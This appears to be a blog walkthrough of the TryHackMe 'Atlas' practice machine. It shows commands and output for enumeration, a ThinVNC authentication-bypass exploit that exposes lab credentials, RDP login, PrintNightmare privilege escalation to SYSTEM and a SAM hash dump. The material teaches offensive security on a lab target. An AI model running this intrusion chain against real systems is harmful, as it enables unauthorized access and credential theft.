---
title: "TryHackMe Atlas Walkthrough"
description: "TryHackMe Machine Walkthrough"
date: 2025-07-09 00:00:00 +0530
categories: [Walkthrough]
tags: [TryHackMe,Atlas,Walkthrough,Windows]
image :
    path : /assets/img/atlas/banner.png
---

- Atlas is a Windows Easy level machine on TryHackMe . we get our initial creds by abusing an authentication bypass in ThinVNC , log in over RDP , and then lift ourselves up to SYSTEM using the infamous PrintNightmare vulnerability .

| Name       | Atlas     |
| ---------- | --------- |
| Level      | Easy      |
| Technology | Windows   |
| Platform   | Tryhackme |

So let's start .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
---------
- the box dropped icmp so i ran nmap with `-Pn` to skip host discovery .

```bash
nmap 10.10.108.45 -Pn
```

```
PORT     STATE SERVICE
3389/tcp open  ms-wbt-server
8080/tcp open  http-proxy
```

- two ports , RDP on 3389 and something on 8080 . let's see what is serving on 8080 .

```bash
whatweb http://10.10.108.45:8080/
```

```
http://10.10.108.45:8080/ [401 Unauthorized] Title[401 Access Denied], WWW-Authenticate[ThinVNC][Digest]
```

- so port 8080 is running `ThinVNC` and it wants authentication . a quick curl confirms the `WWW-Authenticate: Digest realm="ThinVNC"` header .

```bash
curl 10.10.108.45:8080 -v
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
---------
- ThinVNC immediately rings a bell , so i checked searchsploit and found an authentication bypass .

```bash
searchsploit thinvnc
```

```
ThinVNC 1.0b1 - Authentication Bypass | windows/remote/47519.py
```

- this is CVE-2019-17662 , a path traversal in ThinVNC that lets us read the config file holding the credentials . i used MuirlandOracle's cleaner version of the exploit .

```bash
git clone https://github.com/MuirlandOracle/CVE-2019-17662
./CVE-2019-17662.py 10.10.108.45 8080
```

- and it dumped the credentials straight away .

```
[+] Credentials Found!
Username:	Atlas
Password:	H0ldUpTheHe@vens
```

- with RDP open on 3389 , i just used those creds to log in with xfreerdp and mounted a share to move my tools across .

```bash
xfreerdp3 /v:10.10.108.45 /u:Atlas /p:H0ldUpTheHe@vens /cert:ignore +clipboard /dynamic-resolution /drive:share,/tmp
```

![](/assets/img/atlas/20241019091542.png)

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
---------
- once on the desktop i read the user flag and then started enumerating for a way up . i pulled winPEAS over with a quick python http server and ran it .

```bash
python3 -m http.server 8486
```

![](/assets/img/atlas/20241019091912.png)

- if you hit an execution policy error while running tools , remember to bypass it for the current process .

![](/assets/img/atlas/20241019092053.png)

![](/assets/img/atlas/20241019092339.png)

- winPEAS told me this was a Windows Server 2019 Datacenter box , not domain joined , and that the print spooler was alive . that combination points straight at PrintNightmare .

```
OS Name: Microsoft Windows Server 2019 Datacenter
OS Version: 10.0.17763 N/A Build 17763
Hostname: GAIA
```

![](/assets/img/atlas/20241019095138.png)

- PrintNightmare ( CVE-2021-34527 ) is a critical flaw in the Windows Print Spooler service that lets an attacker load a malicious DLL and execute code as SYSTEM . since the spooler was running and unpatched , this was the way in .

![](/assets/img/atlas/20241019100859.png)

- i ran the PrintNightmare PoC pointing at my hosted DLL , and it spawned a new high integrity shell .

![](/assets/img/atlas/20241019102434.png)

![](/assets/img/atlas/20241019102548.png)

- checking the new window with `whoami /groups` showed `BUILTIN\Administrators` and a `Mandatory Label\High Mandatory Level` , so we are effectively admin now .

![](/assets/img/atlas/20241019102732.png)

- from there i dumped the SAM database to pull the local Administrator hash , confirming full control of the box .

```
RID  : 000001f4 (500)
User : Administrator
  Hash NTLM: <redacted>
```

![](/assets/img/atlas/20241019103421.png)

![](/assets/img/atlas/20241019103531.png)

- with administrator secured , the last step was just reading the root flag off the Administrator desktop .

```powershell
type C:\Users\Administrator\Desktop\root.txt
```

- and that wraps up Atlas , a straightforward but fun box that teaches the ThinVNC auth bypass and gives you a clean hands on with PrintNightmare .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
